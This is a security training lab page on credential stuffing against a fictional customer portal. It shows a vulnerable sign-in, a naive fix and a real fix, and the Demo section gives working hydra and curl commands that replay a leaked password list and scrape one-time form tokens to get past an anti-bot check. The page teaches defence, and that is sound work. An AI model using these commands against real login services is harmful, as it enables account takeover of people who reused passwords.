---
id: credential-stuffing
category: A07
vulnerability: Credential stuffing
title: Replaying a leaked password list against the customer portal
target: portal
entry: login
modes: vulnerable, naive, fixed
order: 20
cwe: CWE-307
severity: 4
severity_reason: Leaked passwords open many customer accounts at once
guide-4-field: customer
guide-5-field: secret
guide-5-submit: default
cheatsheet: https://cheatsheetseries.owasp.org/cheatsheets/Credential_Stuffing_Prevention_Cheat_Sheet.html
source: portal/src/variants/credential-stuffing
---

## What

Fjallgear, a hiking forum, was breached last year. Its list of 40 usernames and passwords, one
`user:password` pair per line, now circulates on paste sites. Two of those people are also Nordvik
customers, with the same username, and they chose the same password at Nordvik as at the forum:
Sofia Nyman and Lars Holm.

Nordvik's customer portal was never breached. It does not need to be. The attacker replays the
whole list against the portal's sign-in: every pair is one request, and every customer who reused a
password is signed in. This is **credential stuffing**. It is not guessing, so a strong password
does not help, and the attack needs far fewer requests than a brute force: one per leaked account.

## Demo

**1. Vulnerable.** The attacker box has the leaked list. Its first lines:

```attacker-terminal
head -n 5 /opt/wordlists/fjallgear-leak.txt
```

hydra's `-C` takes such a `user:password` list and tries each pair once, four at a time. A pair
counts as found only when the answer is a redirect (`S=Location`), which is what a sign-in sends:

```attacker-terminal
hydra -I -t 4 -C /opt/wordlists/fjallgear-leak.txt portal -s 3000 http-post-form '/v/credential-stuffing/vulnerable/login:customer=^USER^&secret=^PASS^:S=Location'
```

Two hits: `login: sofia.nyman   password: cloudberry-jam-3` and `login: lars.holm   password:
northern-lights-9`. The trace strip shows `new session for sofia.nyman` among the failed checks. Sign
in as Sofia with curl and open her invoices:

```attacker-terminal
curl -s -c ~/vulnerable.jar -o /dev/null -X POST http://portal:3000/v/credential-stuffing/vulnerable/login -d customer=sofia.nyman -d secret=cloudberry-jam-3 && curl -s -b ~/vulnerable.jar http://portal:3000/v/credential-stuffing/vulnerable/invoices | grep -o 'Welcome back, [^<]*'
```

`Welcome back, sofia.nyman`. Now sign in as Sofia in the Victim pane. Her username:

```victim
sofia.nyman
```

and the password from the leak:

```victim
cloudberry-jam-3
```

Her invoices open: "Welcome back, sofia.nyman".

**2. Naive fix.** Switch to *Naive fix* (press `2`). The developer adds a hidden one-time
`form_token` to the sign-in form "to stop bots": a post without a fresh token is refused. Run hydra
again:

```attacker-terminal
hydra -I -t 4 -C /opt/wordlists/fjallgear-leak.txt portal -s 3000 http-post-form '/v/credential-stuffing/naive/login:customer=^USER^&secret=^PASS^:S=Location'
```

`0 valid password found`. Every answer is "Your sign-in form has expired. Open the sign-in page and
try again.", and the trace shows `sign-in refused: no fresh form token`. But the form gives a token
to anyone who asks for it. A loop that loads the form, cuts the token out of it and posts it with the
next pair does what a browser does:

```attacker-terminal
while IFS=: read -r u p; do t=$(curl -s -c ~/naive.jar http://portal:3000/v/credential-stuffing/naive/login | grep -o 'name="form_token" value="[0-9a-f]*"' | cut -d'"' -f4); curl -s -b ~/naive.jar -o /dev/null -w "%{http_code} $u\n" -X POST http://portal:3000/v/credential-stuffing/naive/login --data-urlencode "customer=$u" --data-urlencode "secret=$p" -d "form_token=$t"; done < /opt/wordlists/fjallgear-leak.txt | grep '^303'
```

`303 sofia.nyman` and `303 lars.holm`: the same two redirects. Sign in as Sofia in the Victim pane
with the two fences above, and her invoices open again.

**3. Fixed.** Switch to *Fixed* (press `3`). Replay the list with hydra:

```attacker-terminal
hydra -I -t 4 -C /opt/wordlists/fjallgear-leak.txt portal -s 3000 http-post-form '/v/credential-stuffing/fixed/login:customer=^USER^&secret=^PASS^:S=Location'
```

and with the loop:

```attacker-terminal
while IFS=: read -r u p; do t=$(curl -s -c ~/fixed.jar http://portal:3000/v/credential-stuffing/fixed/login | grep -o 'name="form_token" value="[0-9a-f]*"' | cut -d'"' -f4); curl -s -b ~/fixed.jar -o /dev/null -w "%{http_code} $u\n" -X POST http://portal:3000/v/credential-stuffing/fixed/login --data-urlencode "customer=$u" --data-urlencode "secret=$p" -d "form_token=$t"; done < /opt/wordlists/fjallgear-leak.txt | grep '^303'
```

hydra finds nothing, and the loop prints nothing. The two right pairs are still right, but the portal
checks every password that signs in against a list of passwords known from breaches. Both are on it,
so neither gets a session, and the answer is the same "Invalid username or password." as for a
wrong password: the attacker can't even tell which pairs were right. The trace (which only the
presenter sees) shows `breached password for sofia.nyman: no session`. Sofia and Lars each get one
mail, "Your Nordvik password was found in a data breach", however often the list is replayed. Sign in
as Sofia in the Victim pane with the two fences above: "Invalid username or password."

## Why

`vulnerable.ts` mounts the portal with its default sign-in and nothing else. The flaw is what is
missing:

```ts
export const vulnerable: ModeFactory = (deps) => stuffingRouter(deps, {}).router;
```

- The password check is correct: the right username and password sign in, and nothing else does.
  But a leaked pair *is* the right username and password. The portal can't tell Sofia from someone
  holding her old forum password.
- Nothing limits how many accounts one client may try, nothing asks for a second factor, and nothing
  checks whether the password is already public.

The naive fix refuses a post that does not bring a fresh token from the form:

```ts
if (!tokens.take(field(req, "form_token"))) {
```

- The token proves that the client loaded the form first, and nothing more. Any HTTP client can load
  the form; a stuffing tool that does so costs one extra request per pair.
- A CSRF token, a hidden field or a "bot check" header all have this shape: a secret handed to every
  visitor is not a secret. It stops one tool, not the attack.

## Fix

`fixed.ts` checks the password as before, and then screens a right password against known breaches
before it starts a session:

```ts
if (breached(kit.secret)) {
```

A hit gets no session and exactly the answer a wrong password gets, so the sign-in is no oracle for
which leaked pairs are right. The customer is told out of band instead, at the stored address: one
mail per 15 minutes, however often the list is replayed:

```ts
if (notices.first(user.id)) mailBreachNotice(deps, res, user);
return kit.refuse(MESSAGES.invalid);
```

`breached()`, the corpus (`breached-sha1.txt`), the notice cap and the mail live in `stuffing.ts`
next to the mode files; the diff below shows only where `fixed.ts` calls them.

- **Screen passwords against breaches.** Here a local corpus (the SHA-1 of every password in the
  leak and of 20 common ones) stands in. In production, ask a service such as Pwned Passwords with a
  k-anonymity range query: send only the first five hex characters of the hash and compare the
  suffixes it returns, so the password never leaves the server. Check at sign-up and on every
  password change too.
- **Then require a second factor.** With MFA, a leaked password alone signs no one in, whether or not
  it is on a list yet.
- **Limit per source as well.** Stuffing tries many accounts once each, so a per-account lockout
  never fires; a limit on failed sign-ins per address (from the connection), and a growing delay,
  slow the replay down.
- **An anti-bot token is not a defence.** Anything the sign-in page hands every visitor, an attacker
  can fetch too. CAPTCHAs raise the cost a little, and only that.
- **What this Fixed mode does not do.** It shows the breach-screen layer only: no second factor and no
  per-source limit. Here every request reaches the portal from the gateway's one address, so a limit
  per address would throttle every visitor at once; a real portal sees the client's address. A
  reused password that no corpus knows yet still signs straight in, so the corpus's coverage is its
  limit. A real portal layers the screen with MFA and limits.

The diff below is the real change between the vulnerable and the fixed code:

## Recap

- Credential stuffing replays pairs leaked by another site: a correct password check signs every
  reused password in.
- Screen passwords against known breaches (k-anonymity range queries), answer a breached password
  like a wrong one, and tell the owner out of band, with a cap on the mail.
- The screen only knows what has leaked so far: this Fixed mode stops at it, and a real portal adds MFA
  and per-source limits on failed sign-ins.
- A token every visitor gets from the form stops one tool, not the attack.
- Weakness: [CWE-307: Improper Restriction of Excessive Authentication Attempts](https://cwe.mitre.org/data/definitions/307.html).
- Further reading: the OWASP [Credential Stuffing Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Credential_Stuffing_Prevention_Cheat_Sheet.html)
  and the [Authentication Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html).
